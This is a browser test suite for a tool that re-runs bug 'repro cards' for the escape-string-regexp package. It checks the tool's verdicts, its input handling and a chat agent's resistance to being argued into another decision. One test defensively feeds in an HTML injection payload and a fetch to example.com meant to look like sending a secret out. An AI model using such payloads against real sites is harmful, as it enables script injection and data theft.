// Can Reproduce in a real browser, first without a key and then with a scripted model.

import assert from "node:assert/strict";
import { readFile, writeFile } from "node:fs/promises";
import { describe } from "node:test";
import { fileURLToPath } from "node:url";
import { packCard } from "../../site/repro-card/card.js";
import { ask, browserTests, connect, consent, decided, lanes, serveDesk, serveOtherSite, text, tooNarrow } from "./support.mjs";

const HYPHEN = "escape-string-regexp";
const EXAMPLE = fileURLToPath(new URL(`../../examples/${HYPHEN}.repro-card.json`, import.meta.url));
const JSDELIVR = ["cdn.jsdelivr.net", "data.jsdelivr.com"];

const { check, site, model, output } = browserTests("can-reproduce", serveDesk);

/** A card made by hand, so a test can put anything on it. */
const card = (more) => ({ format: "repro-card/1", title: "A card", package: HYPHEN, test: "return 1;", expect: 1, made: "2026-12-27T10:00:00.000Z", runs: 2, limitMs: 2000, answers: { "3.0.0": { value: 1 }, "4.0.0": { value: 2 } }, ...more });
const cardAddress = async (more) => `#card=${await packCard(card(more))}`;
/** A test that takes its time, so there is something to stop. */
const SLOW = "await new Promise((done) => setTimeout(done, 1200)); return 1;";

const shown = (page) => page.evaluate(() => [...document.querySelectorAll("#decision, #decision-detail, #decision-next")].map((part) => part.textContent));
const hidden = (page, ...parts) => page.evaluate((all) => all.map((part) => document.querySelector(part).hidden), parts);

describe("Can Reproduce in a real browser", { concurrency: 3 }, () => {
  check("a real card is accepted without a key, release by release", async (visit) => {
    const page = await visit();
    await page.waitFor("the chat to load", () => /needs a key first/.test(document.querySelector("#assistant-status").textContent));
    assert.equal(page.asked.size, 0, "nothing is asked of anyone before the click");
    assert.deepEqual(await hidden(page, "#sheet", "#blank"), [true, false]);

    await page.click('[data-sample="holds-up"]');
    assert.equal(await decided(page), "accepted");
    assert.equal(await text(page, "#stamp"), "Accepted");
    const [decision, detail, next] = await shown(page);
    assert.equal(decision, "Accepted. The bug shows up here too.");
    assert.match(detail, /^2\.0\.0 broke it\. 3\.0\.0 fixed it\. All 10 releases I could compare gave the same result as on the card\./);
    assert.match(next, /^3\.0\.0 already fixed it, so the reporter can upgrade\./);
    const { "2.0.0": bad, ...others } = await lanes(page);
    assert.equal(bad, "fail, fail");
    assert.ok(Object.keys(others).length >= 9);
    assert.deepEqual([...new Set(Object.values(others))].filter((tile) => tile !== "none, pass"), ["pass, pass"]);
    assert.match(await text(page, "#lane-line"), /^2\.0\.0 On the card it fails: it threw SyntaxError: [^]* Here it fails: it threw SyntaxError: /);

    assert.match(await text(page, "#reply-text"), /^Thank you for the repro card\. I ran it again, and the bug shows up here too\./);
    assert.match(await page.evaluate(() => location.hash), /^#card=[\w-]+$/, "the card is in the address");
    assert.equal(await page.evaluate(() => document.activeElement.id), "card-title");
    assert.deepEqual([...page.asked].sort(), JSDELIVR);
    assert.deepEqual(await tooNarrow(page), [], "widths where something sticks out");
  });

  check("each made up card goes back for the reason it was made for", async (visit) => {
    const page = await visit("", { width: 390, height: 844, mobile: true });
    const result = async (sample) => {
      await page.click(`[data-sample="${sample}"]`);
      await page.waitFor("the check to start", () => document.querySelector("#desk").dataset.state === "checking");
      assert.equal(await decided(page), "refused", sample);
      assert.equal(await text(page, "#stamp"), "Refused");
      assert.equal(await text(page, "#card-made"), "Repro card, made up to try the desk.");
      return [...await shown(page), await lanes(page)];
    };
    const [forged, what, next, tiles] = await result("forged");
    assert.equal(forged, "Refused. The releases do not give the answers on this card.");
    assert.match(what, /^2\.0\.0 passes on the card and fails here\. 5\.0\.0 fails on the card and passes here\. The card says: 5\.0\.0 broke it\. That is the newest release that ran\. I see: 2\.0\.0 broke it\. 3\.0\.0 fixed it\.$/);
    assert.match(next, /^Somebody may have changed the answers/);
    assert.deepEqual([tiles["2.0.0"], tiles["5.0.0"], tiles["1.0.5"]], ["pass, fail, apart", "fail, pass, apart", "pass, pass"]);
    assert.deepEqual(await tooNarrow(page), [], "widths where something sticks out");
    await page.resize({ width: 390, height: 844, mobile: true });

    const [gone, detail] = await result("does-not-reproduce");
    assert.equal(gone, "Refused. The bug does not show up here.");
    assert.match(detail, /^7\.0\.0, 7\.0\.1, 7\.1\.0 and 4 more fail on the card and pass here\./);

    const [node, why, limits] = await result("cannot-run");
    assert.equal(node, "Refused. This card cannot run here.");
    assert.match(why, /needs Node's child_process module, which a browser worker does not have\./);
    assert.match(limits, /says nothing against the report/);
    assert.match(await text(page, "#reply-text"), /That is a limit of the tool and says nothing against your report\./);
  });

  check("a card is taken by its link, by what is in its file and as the file", async (visit) => {
    const page = await visit();
    const json = await readFile(EXAMPLE, "utf8");
    const link = `https://anandb71.github.io/first-bad-release/card.html#card=${await packCard(JSON.parse(json))}`;
    const paste = async (input) => {
      await page.fill("#card-input", input);
      await page.click('#card-form button[type="submit"]');
    };
    for (const give of [() => paste(link), () => paste(json), () => page.chooseFile("#card-file", EXAMPLE)]) {
      await give();
      assert.equal(await decided(page), "accepted");
      assert.equal(await text(page, "#card-title"), "An escaped hyphen breaks unicode patterns");
      await page.click("#clear");
      await page.waitFor("the empty desk", () => document.querySelector("#desk").dataset.state === "empty");
      assert.equal(await page.evaluate(() => location.hash), "");
    }
    // A card that is too long for a link comes by file or text, and offers no link.
    const noise = Array.from({ length: 7900 }, () => String.fromCharCode(33 + Math.floor(Math.random() * 90))).join("").replaceAll("*/", "**");
    await paste(JSON.stringify(card({ title: "Long", test: `/*${noise}*/ return 1;` })));
    assert.equal(await decided(page), "refused");
    assert.deepEqual([await hidden(page, "#copy-link"), await page.evaluate(() => location.hash)], [[true], ""]);
  });

  check("a card in the address lies on the desk, and runs only when the visitor says so", async (visit) => {
    const page = await visit(await cardAddress());
    await page.waitFor("the card", () => document.querySelector("#desk").dataset.state === "ready");
    assert.deepEqual([await text(page, "#card-title"), (await shown(page))[0]], ["A card", "Nothing is decided yet."]);
    assert.deepEqual([page.asked.size, await lanes(page)], [0, { "3.0.0": "pass, none", "4.0.0": "fail, none" }]);
    assert.match(await page.evaluate(() => document.querySelector("#open-reporter").href), /^https:\/\/anandb71\.github\.io\/first-bad-release\/card\.html#card=[\w-]+$/);
    await page.click("#check");
    assert.equal(await decided(page), "refused");
    // The page loads again after a key is saved. The card is still there, and undecided again.
    await connect(page, model);
    await page.waitFor("the card again", () => document.querySelector("#desk").dataset.state === "ready");
    assert.equal(await text(page, "#card-title"), "A card");
    // Another card in the address takes its place.
    await page.evaluate((hash) => { location.hash = hash; }, await cardAddress({ title: "Another" }));
    await page.waitFor("the other card", () => document.querySelector("#card-title").textContent === "Another");
  });

  check("something that is no card is explained, and the desk stays as it was", async (visit) => {
    const page = await visit(await cardAddress());
    await page.waitFor("the card", () => document.querySelector("#desk").dataset.state === "ready");
    const refused = async (input, reason) => {
      await page.fill("#card-input", input);
      await page.click('#card-form button[type="submit"]');
      await page.waitFor(`"${reason}"`, (words) => document.querySelector("#form-message").textContent === words, { args: [reason] });
    };
    await refused("", "Give me a card: its link, or what is in its file.");
    await refused(`https://example.com/${(await cardAddress()).slice(0, -20)}`, "This link does not hold a whole card. It may have been cut off, or changed on the way.");
    const file = `${output}not-a-card.json`;
    await writeFile(file, '{"name":"something else"}');
    await page.chooseFile("#card-file", file);
    await page.waitFor("the reason", () => document.querySelector("#form-message").textContent === "This is not a repro card.");
    assert.deepEqual([await text(page, "#card-title"), page.asked.size], ["A card", 0]);
    await page.click('[data-sample="holds-up"]');
    assert.equal(await decided(page), "accepted");
    assert.equal(await text(page, "#form-message"), "");
  });

  check("a check can be stopped, and a card that comes in during one has its own say", async (visit) => {
    const page = await visit(await cardAddress({ title: "Slow", test: SLOW }));
    const checking = () => page.waitFor("the check to start", () => document.querySelector("#desk").dataset.state === "checking" && document.querySelector('#lanes [data-state="waiting"]'));
    await page.click("#check");
    await checking();
    await page.click("#stop");
    assert.equal(await decided(page), "error");
    assert.deepEqual((await shown(page)).slice(0, 2), ["Stopped.", "Nothing was decided."]);
    assert.deepEqual(await hidden(page, "#stamp", "#copy-reply", "#reply"), [true, true, true]);
    assert.deepEqual(await lanes(page), { "3.0.0": "pass, none", "4.0.0": "fail, none" });

    await page.click("#check");
    await checking();
    await page.click('[data-sample="holds-up"]');
    assert.equal(await decided(page), "accepted");
    await new Promise((resolve) => setTimeout(resolve, 1500));
    assert.deepEqual([await text(page, "#card-title"), (await shown(page))[0], (await lanes(page))["2.0.0"]], ["An escaped hyphen breaks unicode patterns", "Accepted. The bug shows up here too.", "fail, fail"]);
  });

  check("the lanes work from the keyboard", async (visit) => {
    const page = await visit(await cardAddress({ answers: { "1.0.5": { value: 1 }, "2.0.0": { value: 2 }, "3.0.0": { value: 1 } } }));
    await page.click('#lanes [data-version="2.0.0"] button');
    const after = async (key) => {
      await page.press(key);
      return page.evaluate(() => [document.activeElement.closest("li")?.dataset.version, document.querySelector("#lane-line").textContent, document.querySelectorAll('#lanes button[tabindex="0"]').length]);
    };
    assert.deepEqual(await after("ArrowRight"), ["3.0.0", "3.0.0 On the card it passes: it gave 1.", 1]);
    assert.deepEqual(await after("Home"), ["1.0.5", "1.0.5 On the card it passes: it gave 1.", 1]);
    assert.deepEqual(await after("End"), ["3.0.0", "3.0.0 On the card it passes: it gave 1.", 1]);
    assert.deepEqual(await after("ArrowRight"), ["3.0.0", "3.0.0 On the card it passes: it gave 1.", 1]);
  });

  check("a hostile card shows as text, and a trick in its test is pointed out", async (visit) => {
    const markup = "<img src=x onerror=\"document.title='taken over'\">";
    const page = await visit(await cardAddress({
      title: markup, expect: markup, answers: { "3.0.0": { value: markup }, "4.0.0": { value: `${markup}${markup}` } },
      test: `try { await fetch("https://example.com/?secret"); return "got out"; } catch {}\nreturn String(pkg.default).length && ${JSON.stringify(markup)};`,
    }));
    assert.equal(await text(page, "#card-title"), markup);
    assert.equal(await text(page, "#closer"), "This one speaks of the source text of a function. Make sure that it does not fail on purpose.");
    await page.click("#check");
    assert.equal(await decided(page), "refused");
    assert.match((await shown(page))[1], /^4\.0\.0 fails on the card and passes here\./);
    assert.equal(await page.evaluate(() => document.querySelectorAll("main img").length), 0);
    assert.match(await page.evaluate(() => document.title), /^Can Reproduce/);
    assert.deepEqual([...page.asked].sort(), JSDELIVR);
  });

  check("without jsDelivr nothing is decided", async (visit) => {
    const nothing = await visit("", { web: [], expect: [/ERR_TUNNEL_CONNECTION_FAILED/] });
    await nothing.click('[data-sample="holds-up"]');
    assert.equal(await decided(nothing), "error");
    assert.deepEqual((await shown(nothing)).slice(0, 2), ["The card was not checked.", "Could not reach jsDelivr for the list of releases. Check your connection and try again."]);

    const onlyTheList = await visit("", { web: ["data.jsdelivr.com"], expect: [/ERR_TUNNEL_CONNECTION_FAILED/] });
    await onlyTheList.click('[data-sample="holds-up"]');
    assert.equal(await decided(onlyTheList), "error");
    assert.deepEqual((await shown(onlyTheList)).slice(0, 2), ["The card was not checked.", "jsDelivr could not be reached for every release, so nothing was decided. Check your connection and try again."]);
    assert.deepEqual(await hidden(onlyTheList, "#stamp", "#reply"), [true, true]);
  });

  check("a card can be checked when the chat cannot load", async (visit) => {
    const page = await visit("", { expect: [/runtime\/index\.js/] });
    await page.send("Network.setBlockedURLs", { urls: ["*/runtime/index.js"] });
    await page.goto(site.url);
    await page.waitFor("the message", () => document.querySelector("#assistant-status").textContent.startsWith("The card desk could not load."));
    await page.click('[data-sample="holds-up"]');
    assert.equal(await decided(page), "accepted");
  });

  check("the questions the desk suggests work, and nobody talks it into another decision", async (visit) => {
    const page = await visit();
    await connect(page, model);
    const { networks: [{ sample_queries: questions }] } = JSON.parse(await readFile(new URL("../../maintainer/agent-manifest.json", import.meta.url), "utf8"));
    const answers = [
      /^Accepted\. The bug shows up here too\.[^]*Read the test before you act on it\.$/,
      /^Refused\. The releases do not give the answers on this card\. 2\.0\.0 passes on the card and fails here\./,
      /^The test is about escape-string-regexp and expects true\./,
      /^First Bad Release answered: .*declined/i,
      /^Refused\. The bug does not show up here\./,
    ];
    assert.equal(questions.length, answers.length);
    for (const [index, question] of questions.entries()) {
      const meanwhile = () => question.includes("Ask First Bad Release") && consent(page, "First Bad Release", "decline");
      assert.match(await ask(page, question, meanwhile), answers[index], question);
      await page.click("#ns-newchat");
    }
    assert.equal(await text(page, "#stamp"), "Refused", "the page shows the same decision");
    assert.ok(![...page.asked].some((host) => host.endsWith("github.io")), "the partner heard nothing");
  });

  check("an agent on another site can have a card checked", async (visit) => {
    const other = await serveOtherSite({ address: `${site.url}can_reproduce`, label: "Can Reproduce" });
    try {
      const page = await visit(other.url);
      await connect(page, model);
      const link = `${site.url}#card=${await packCard(JSON.parse(await readFile(EXAMPLE, "utf8")))}`;
      const answer = await ask(page, `Does this hold up? ${link}`, () => consent(page, "Can Reproduce"));
      assert.match(answer, /^Can Reproduce says: \*{0,2}Accepted\. The bug shows up here too\./);
    } finally {
      await other.close();
    }
  });
});
